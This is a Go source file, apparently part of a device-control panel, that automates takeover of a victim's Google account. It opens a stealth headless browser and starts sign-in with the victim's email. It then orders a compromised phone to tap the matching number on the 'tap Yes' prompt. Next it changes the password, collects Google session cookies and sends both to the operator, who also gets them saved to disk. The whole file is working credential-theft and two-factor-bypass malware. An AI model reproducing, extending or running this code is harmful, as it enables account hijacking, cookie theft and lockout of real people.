package main

import (
	"context"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"math/big"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/go-rod/rod"
	"github.com/go-rod/rod/lib/launcher"
	"github.com/go-rod/stealth"
)

const (
	stealTimeout = 120 * time.Second
	stealPassLen = 16
)

type StealStatus string

const (
	stealPending      StealStatus = "pending"
	stealRunning      StealStatus = "running"
	stealWaitDevice   StealStatus = "waiting_device"
	stealChangingPass StealStatus = "changing_pass"
	stealDone         StealStatus = "done"
	stealFailed       StealStatus = "failed"
	stealCancelled    StealStatus = "cancelled"
)

type StealCookie struct {
	Name   string `json:"name"`
	Value  string `json:"value"`
	Domain string `json:"domain"`
}

type StealSession struct {
	ID        string        `json:"id"`
	UID       string        `json:"uid"`
	Email     string        `json:"email"`
	Status    StealStatus   `json:"status"`
	Steps     []string      `json:"steps"`
	Pass      string        `json:"pass,omitempty"`
	Cookies   []StealCookie `json:"cookies,omitempty"`
	Error     string        `json:"error,omitempty"`
	StartedAt time.Time     `json:"started_at"`
	EndedAt   *time.Time    `json:"ended_at,omitempty"`

	mu      sync.Mutex
	ackChan chan bool
	cancel  context.CancelFunc
}

type StealStore struct {
	mu       sync.Mutex
	saveMu   sync.Mutex
	sessions map[string]*StealSession
	sem      chan struct{}
	hub      *Hub
}

func NewStealStore(h *Hub) *StealStore {
	return &StealStore{
		sessions: make(map[string]*StealSession),
		sem:      make(chan struct{}, 3),
		hub:      h,
	}
}

func (s *StealStore) Start(uid, email string) (*StealSession, error) {
	s.mu.Lock()
	// Reuse an in-flight session before touching the global run semaphore: a
	// duplicate start must return the existing session even when all 3 slots
	// are taken by other devices.
	for _, other := range s.sessions {
		other.mu.Lock()
		active := other.UID == uid && other.Status != stealDone && other.Status != stealFailed &&
			other.Status != stealCancelled
		other.mu.Unlock()
		if active {
			s.mu.Unlock()
			return other, nil
		}
	}
	select {
	case s.sem <- struct{}{}:
	default:
		s.mu.Unlock()
		return nil, fmt.Errorf("já existem 3 sessões de roubo ativas; aguarde uma terminar")
	}
	id := stealRandHex(8)
	sess := &StealSession{
		ID:        id,
		UID:       uid,
		Email:     email,
		Status:    stealPending,
		Steps:     []string{},
		StartedAt: time.Now(),
		ackChan:   make(chan bool, 1),
	}
	s.pruneLocked(30 * time.Minute)
	s.sessions[id] = sess
	s.mu.Unlock()
	go func() {
		defer func() { <-s.sem }()
		defer func() {
			if r := recover(); r != nil {
				s.fail(sess, fmt.Sprintf("pânico no navegador: %v", r))
			}
		}()
		s.run(sess)
	}()
	return sess, nil
}

// pruneLocked drops terminal sessions after ttl; caller holds s.mu.
func (s *StealStore) pruneLocked(ttl time.Duration) {
	for id, sess := range s.sessions {
		sess.mu.Lock()
		dead := sess.Status == stealDone || sess.Status == stealFailed || sess.Status == stealCancelled
		ended := sess.EndedAt
		sess.mu.Unlock()
		if dead && ended != nil && time.Since(*ended) > ttl {
			delete(s.sessions, id)
		}
	}
}

// SessionUID returns the device UID a session belongs to, or "".
func (s *StealStore) SessionUID(id string) string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if sess, ok := s.sessions[id]; ok {
		return sess.UID
	}
	return ""
}

func (s *StealStore) Cancel(id string) bool {
	s.mu.Lock()
	sess, ok := s.sessions[id]
	s.mu.Unlock()
	if !ok {
		return false
	}
	sess.mu.Lock()
	if sess.cancel != nil {
		sess.cancel()
	}
	now := time.Now()
	if sess.Status != stealDone && sess.Status != stealFailed {
		sess.Status = stealCancelled
		sess.EndedAt = &now
	}
	sess.mu.Unlock()
	s.pushEvent(sess)
	s.saveSession(sess)
	return true
}

func (s *StealStore) GetAll(uid string) []*StealSession {
	s.mu.Lock()
	defer s.mu.Unlock()
	var out []*StealSession
	for _, sess := range s.sessions {
		if sess.UID == uid {
			out = append(out, sess)
		}
	}
	return out
}

// AckDevice unblocks the goroutine waiting for device confirmation.
func (s *StealStore) AckDevice(uid string, ackOK bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, sess := range s.sessions {
		if sess.UID != uid {
			continue
		}
		sess.mu.Lock()
		waiting := sess.Status == stealWaitDevice
		sess.mu.Unlock()
		if waiting {
			select {
			case sess.ackChan <- ackOK:
			default:
			}
			return
		}
	}
}

func (s *StealStore) LoadHistory(uid string) []json.RawMessage {
	data, err := os.ReadFile(fmt.Sprintf("data/steal_%s.json", uid))
	if err != nil {
		return nil
	}
	var list []json.RawMessage
	_ = json.Unmarshal(data, &list)
	return list
}

// ── automation ─────────────────────────────────────────────────────────────

func (s *StealStore) run(sess *StealSession) {
	defer s.saveSession(sess)

	ctx, cancel := context.WithTimeout(context.Background(), stealTimeout+30*time.Second)
	sess.mu.Lock()
	sess.cancel = cancel
	cancelled := sess.Status == stealCancelled
	sess.mu.Unlock()
	defer cancel()
	if cancelled {
		// Cancel() arrived between Start and this goroutine.
		s.pushEvent(sess)
		return
	}

	s.step(sess, "Abrindo o navegador")

	u, err := launcher.New().
		Context(ctx).
		Headless(true).
		Set("--disable-blink-features", "AutomationControlled").
		Set("--no-sandbox").
		Set("--disable-dev-shm-usage").
		Set("--window-size", "1280,800").
		Launch()
	if err != nil {
		s.fail(sess, "Não foi possível iniciar o Chromium: "+err.Error())
		return
	}

	browser := rod.New().ControlURL(u).Context(ctx).MustConnect()
	defer browser.MustClose()

	// stealth.MustPage opens a new page with anti-bot JS patches applied.
	page := stealth.MustPage(browser)

	s.step(sess, "Abrindo o Google Sign-In")
	if navErr := rod.Try(func() {
		page.MustNavigate("https://accounts.google.com/v3/signin/identifier?flowName=GlifWebSignIn&flowEntry=ServiceLogin")
		page.MustWaitLoad()
	}); navErr != nil {
		s.fail(sess, "Falha na navegação: "+navErr.Error())
		return
	}
	time.Sleep(1200 * time.Millisecond)

	// Log what the page actually loaded
	var pageURL, pageTitle string
	_ = rod.Try(func() { pageURL = page.MustInfo().URL })
	_ = rod.Try(func() { pageTitle = page.MustInfo().Title })
	s.step(sess, fmt.Sprintf("Página: %s | %s", pageURL, pageTitle))

	// Instant JS check: never hangs and reports what is actually in the DOM
	s.step(sess, "Verificando o DOM via JS")
	jsCheck, jsErr := page.Eval(`() => {
		const el = document.querySelector('input[type="email"], #identifierId, input[name="identifier"]');
		if (el) return "found:" + el.tagName + "#" + el.id + "." + el.className;
		const inputs = Array.from(document.querySelectorAll('input')).map(i => i.type+":"+i.name+":"+i.id).join(", ");
		return "no_email_input. inputs: [" + inputs + "] body: " + document.body.innerText.slice(0,300);
	}`)
	if jsErr != nil {
		s.fail(sess, "Erro de avaliação JS: "+jsErr.Error())
		return
	}
	jsResult := jsCheck.Value.String()
	s.step(sess, "DOM: "+jsResult)

	if !strings.HasPrefix(jsResult, "found:") {
		s.fail(sess, "Campo email ausente no DOM: "+jsResult)
		return
	}

	s.step(sess, "Procurando campo email")
	type findRes struct {
		el  *rod.Element
		err error
	}
	ch := make(chan findRes, 1)
	go func() {
		el, err := page.Element(`input[type="email"]`)
		if err != nil {
			el, err = page.Element(`#identifierId`)
		}
		ch <- findRes{el, err}
	}()
	var emailEl *rod.Element
	select {
	case r := <-ch:
		if r.err != nil {
			s.fail(sess, "Não foi possível obter o elemento email: "+r.err.Error())
			return
		}
		emailEl = r.el
	case <-time.After(15 * time.Second):
		s.fail(sess, "Tempo esgotado ao obter o elemento email (15 s)")
		return
	case <-ctx.Done():
		return
	}

	s.step(sess, fmt.Sprintf("Digitando %s", sess.Email))
	if err := rod.Try(func() {
		emailEl.MustClick()
		emailEl.MustSelectAllText()
		emailEl.MustInput(sess.Email)
	}); err != nil {
		s.fail(sess, "Erro ao digitar o email: "+err.Error())
		return
	}
	time.Sleep(400 * time.Millisecond)

	s.step(sess, "Clicando em «Avançar» após o email")
	clickedNext := false
	if err := rod.Try(func() {
		page.MustElement(`#identifierNext`).MustClick()
		clickedNext = true
	}); err != nil {
		// fallback: find the button by text
		if err2 := rod.Try(func() {
			page.MustElementR(`button`, `(?i)next|avançar|далее`).MustClick()
			clickedNext = true
		}); err2 != nil {
			s.fail(sess, "Botão «Avançar» não encontrado: "+err.Error())
			return
		}
	}
	s.step(sess, fmt.Sprintf("«Avançar» clicado (%v), aguardando a página carregar", clickedNext))

	// SPA: there is no load event; wait until the UI stops mutating the DOM
	stealWaitIdle(page, ctx, 4*time.Second)
	time.Sleep(1500 * time.Millisecond)
	s.step(sess, "Página carregada, continuando")

	// Dump current page URL/title for debugging
	var dbgURL, dbgTitle string
	_ = rod.Try(func() { dbgURL = page.MustInfo().URL })
	_ = rod.Try(func() { dbgTitle = page.MustInfo().Title })
	s.step(sess, fmt.Sprintf("URL: %s | %s", dbgURL, dbgTitle))

	// First "Try another way"
	s.step(sess, "Clicando em «Outra forma» (1)")
	if err1 := stealClickByText(page, `(?i)outra forma|outro método|try another way|forgot|забыли пароль|другие варианты`); err1 != nil {
		s.fail(sess, "Botão «Outra forma» não encontrado: "+err1.Error())
		return
	}
	s.step(sess, "«Outra forma» (1) clicado")
	stealWaitIdle(page, ctx, 2*time.Second)
	time.Sleep(1000 * time.Millisecond)

	// Second "Try another way" (may not exist on all accounts, ignore error)
	s.step(sess, "Clicando em «Outra forma» (2)")
	_ = stealClickByText(page, `(?i)outra forma|outro método|try another way|другие варианты|more options`)
	stealWaitIdle(page, ctx, 2*time.Second)
	time.Sleep(1000 * time.Millisecond)

	_ = rod.Try(func() { dbgURL = page.MustInfo().URL })
	_ = rod.Try(func() { dbgTitle = page.MustInfo().Title })
	s.step(sess, fmt.Sprintf("URL após «Outra forma»: %s | %s", dbgURL, dbgTitle))

	// Pick "Tap Yes on phone" / device verification option
	s.step(sess, "Selecionando confirmação pelo dispositivo")
	if devErr := stealClickByText(page, `(?i)no seu telefone|on your phone|на телефоне|toque em sim|tap yes|нажмите да|get a notification|уведомлени|use your phone|телефон|device`); devErr != nil {
		s.fail(sess, "Opção «Confirmação no dispositivo» não encontrada: "+devErr.Error())
		return
	}
	s.step(sess, "Opção do dispositivo selecionada")
	stealWaitIdle(page, ctx, 3*time.Second)
	time.Sleep(2000 * time.Millisecond)

	// Parse verification number from the page
	s.step(sess, "Procurando código de confirmação")
	code := stealParseCode(page)
	if code == "" {
		s.fail(sess, "Código de confirmação não encontrado na página")
		return
	}

	s.step(sess, fmt.Sprintf("Aguardando confirmação no dispositivo (código: %s)", code))
	sess.mu.Lock()
	sess.Status = stealWaitDevice
	sess.mu.Unlock()
	s.pushEvent(sess)

	// Send tap command to device
	s.hub.mu.Lock()
	d := s.hub.devices[sess.UID]
	if d == nil || !d.Online || d.conn == nil {
		s.hub.mu.Unlock()
		s.fail(sess, "Dispositivo offline")
		return
	}
	writeDevice(d.conn, d, map[string]any{
		"type":   "cmd",
		"action": "steal_node_tap",
		"code":   code,
	})
	s.hub.mu.Unlock()

	// Wait for device ACK
	select {
	case ackOK := <-sess.ackChan:
		if !ackOK {
			s.fail(sess, "O dispositivo não conseguiu tocar no elemento")
			return
		}
	case <-time.After(stealTimeout):
		s.fail(sess, "O dispositivo não respondeu em 120 s")
		return
	case <-ctx.Done():
		s.fail(sess, "Sessão cancelada")
		return
	}

	s.step(sess, "Dispositivo confirmou — continuando")
	time.Sleep(3500 * time.Millisecond)
	_ = rod.Try(func() { page.MustWaitLoad() })

	// Change password
	sess.mu.Lock()
	sess.Status = stealChangingPass
	sess.mu.Unlock()
	s.step(sess, "Alterando a senha")
	if chgErr := stealClickByText(page, `(?i)alterar senha|change password|изменить пароль|change your password|create password|reset password|поменяйте`); chgErr != nil {
		s.fail(sess, "Botão de alteração de senha não encontrado")
		return
	}
	time.Sleep(1500 * time.Millisecond)

	newPass := stealGenPass(stealPassLen)
	if pwErr := stealFillPasswords(page, newPass); pwErr != nil {
		s.fail(sess, "Não foi possível preencher os campos de senha: "+pwErr.Error())
		return
	}
	time.Sleep(400 * time.Millisecond)

	if saveErr := stealClickByText(page, `(?i)^salvar$|^save$|^сохранить$|save password|сохранить пароль|^concluir$|^done$|^готово$|next|avançar|далее|confirm`); saveErr != nil {
		s.fail(sess, "Botão de salvar não encontrado: "+saveErr.Error())
		return
	}
	time.Sleep(2500 * time.Millisecond)
	_ = rod.Try(func() { page.MustWaitLoad() })

	// Harvest cookies
	s.step(sess, "Coletando cookies")
	var cookies []StealCookie
	if rawCookies, cookieErr := page.Cookies(nil); cookieErr == nil {
		for _, c := range rawCookies {
			if strings.Contains(c.Domain, "google") || strings.Contains(c.Domain, "accounts") {
				cookies = append(cookies, StealCookie{Name: c.Name, Value: c.Value, Domain: c.Domain})
			}
		}
	}

	now := time.Now()
	sess.mu.Lock()
	sess.Status = stealDone
	sess.Pass = newPass
	sess.Cookies = cookies
	sess.EndedAt = &now
	sess.Steps = append(sess.Steps, fmt.Sprintf("✓ Concluído. Senha: %s, cookies: %d", newPass, len(cookies)))
	sess.mu.Unlock()
	s.pushEvent(sess)
}

// stealWaitIdle waits for network idle up to maxWait without failing on timeout.
func stealWaitIdle(page *rod.Page, ctx context.Context, maxWait time.Duration) {
	idleCtx, cancel := context.WithTimeout(ctx, maxWait)
	defer cancel()
	_ = rod.Try(func() { page.Context(idleCtx).MustWaitIdle() })
}

// ── element helpers ─────────────────────────────────────────────────────────

// stealClickByText finds the first visible element matching regexPattern and clicks it.
func stealClickByText(page *rod.Page, regexPattern string) error {
	// Fast path: ElementR with broad selector
	candidateSelectors := []string{
		`a`, `button`, `[role="button"]`, `[jsname]`, `li`, `[jscontroller]`, `span[role]`,
	}
	for _, sel := range candidateSelectors {
		if err := rod.Try(func() {
			page.MustElementR(sel, regexPattern).MustClick()
		}); err == nil {
			return nil
		}
	}
	// Slow path: walk all interactive elements and match text
	re, compErr := regexp.Compile(regexPattern)
	if compErr != nil {
		return compErr
	}
	var matched bool
	_ = rod.Try(func() {
		els := page.MustElements(`a,button,[role="button"],[jsname],li`)
		for _, el := range els {
			txt, e := el.Text()
			if e == nil && re.MatchString(txt) {
				el.MustClick()
				matched = true
				return
			}
		}
	})
	if matched {
		return nil
	}
	return fmt.Errorf("no element matching %q", regexPattern)
}

func stealFillPasswords(page *rod.Page, pass string) error {
	inputs, err := page.Elements(`input[type="password"]`)
	if err != nil || len(inputs) == 0 {
		return fmt.Errorf("campos de senha não encontrados")
	}
	fill := func(el *rod.Element) {
		el.MustClick()
		el.MustSelectAllText()
		el.MustInput(pass)
	}
	return rod.Try(func() {
		fill(inputs[0])
		time.Sleep(300 * time.Millisecond)
		if len(inputs) >= 2 {
			fill(inputs[1])
		}
	})
}

func stealParseCode(page *rod.Page) string {
	numRe := regexp.MustCompile(`\b(\d{1,3})\b`)
	knownSels := []string{".lrZ0de", "[jsname='B34EJ'] span", "strong", "b"}
	for _, sel := range knownSels {
		el, err := page.Element(sel)
		if err != nil {
			continue
		}
		txt, err := el.Text()
		if err != nil {
			continue
		}
		if m := numRe.FindString(strings.TrimSpace(txt)); m != "" {
			return m
		}
	}
	// Full body scan
	bodyEl, err := page.Element("body")
	if err != nil {
		return ""
	}
	body, err := bodyEl.Text()
	if err != nil {
		return ""
	}
	patterns := []*regexp.Regexp{
		regexp.MustCompile(`(?i)tap (\d+) on`),
		regexp.MustCompile(`(?i)toque em (\d+)|нажмите (\d+)`),
		regexp.MustCompile(`(?i)select (\d+)`),
		regexp.MustCompile(`(?i)selecione (\d+)|выберите (\d+)`),
	}
	for _, p := range patterns {
		if m := p.FindStringSubmatch(body); len(m) > 1 {
			// Alternations carry the number in different groups; the first
			// non-empty group is the code.
			for _, g := range m[1:] {
				if g != "" {
					return g
				}
			}
		}
	}
	return ""
}

func stealGenPass(n int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, n)
	for i := range b {
		v, _ := rand.Int(rand.Reader, big.NewInt(int64(len(chars))))
		b[i] = chars[v.Int64()]
	}
	return string(b)
}

func stealRandHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return fmt.Sprintf("%x", b)
}

// ── store helpers ───────────────────────────────────────────────────────────

func (s *StealStore) step(sess *StealSession, msg string) {
	sess.mu.Lock()
	if sess.Status == stealPending {
		sess.Status = stealRunning
	}
	sess.Steps = append(sess.Steps, msg)
	sess.mu.Unlock()
	s.pushEvent(sess)
}

func (s *StealStore) fail(sess *StealSession, msg string) {
	now := time.Now()
	sess.mu.Lock()
	if sess.Status != stealCancelled {
		sess.Status = stealFailed
	}
	sess.Error = msg
	sess.EndedAt = &now
	sess.Steps = append(sess.Steps, "✗ "+msg)
	sess.mu.Unlock()
	s.pushEvent(sess)
	s.saveSession(sess)
}

func (s *StealStore) pushEvent(sess *StealSession) {
	sess.mu.Lock()
	payload := map[string]any{
		"type":       "event",
		"event":      "steal_event",
		"id":         sess.UID,
		"session_id": sess.ID,
		"uid":        sess.UID,
		"email":      sess.Email,
		"status":     string(sess.Status),
		"steps":      append([]string{}, sess.Steps...),
	}
	if sess.Pass != "" {
		payload["pass"] = sess.Pass
	}
	if sess.Cookies != nil {
		payload["cookies"] = sess.Cookies
	}
	if sess.Error != "" {
		payload["error"] = sess.Error
	}
	sess.mu.Unlock()
	s.hub.mu.Lock()
	s.hub.eventToUILocked(payload, sess.UID)
	s.hub.mu.Unlock()
}

func (s *StealStore) saveSession(sess *StealSession) {
	sess.mu.Lock()
	data, _ := json.MarshalIndent(sess, "", "  ")
	uid := sess.UID
	sess.mu.Unlock()

	path := fmt.Sprintf("data/steal_%s.json", uid)
	s.saveMu.Lock()
	defer s.saveMu.Unlock()
	var list []json.RawMessage
	if existing, err := os.ReadFile(path); err == nil {
		_ = json.Unmarshal(existing, &list)
	}
	list = append(list, data)
	if len(list) > 100 {
		list = list[len(list)-100:]
	}
	out, _ := json.MarshalIndent(list, "", "  ")
	tmp := path + ".tmp"
	if os.WriteFile(tmp, out, 0600) == nil {
		_ = os.Rename(tmp, path)
	}
}
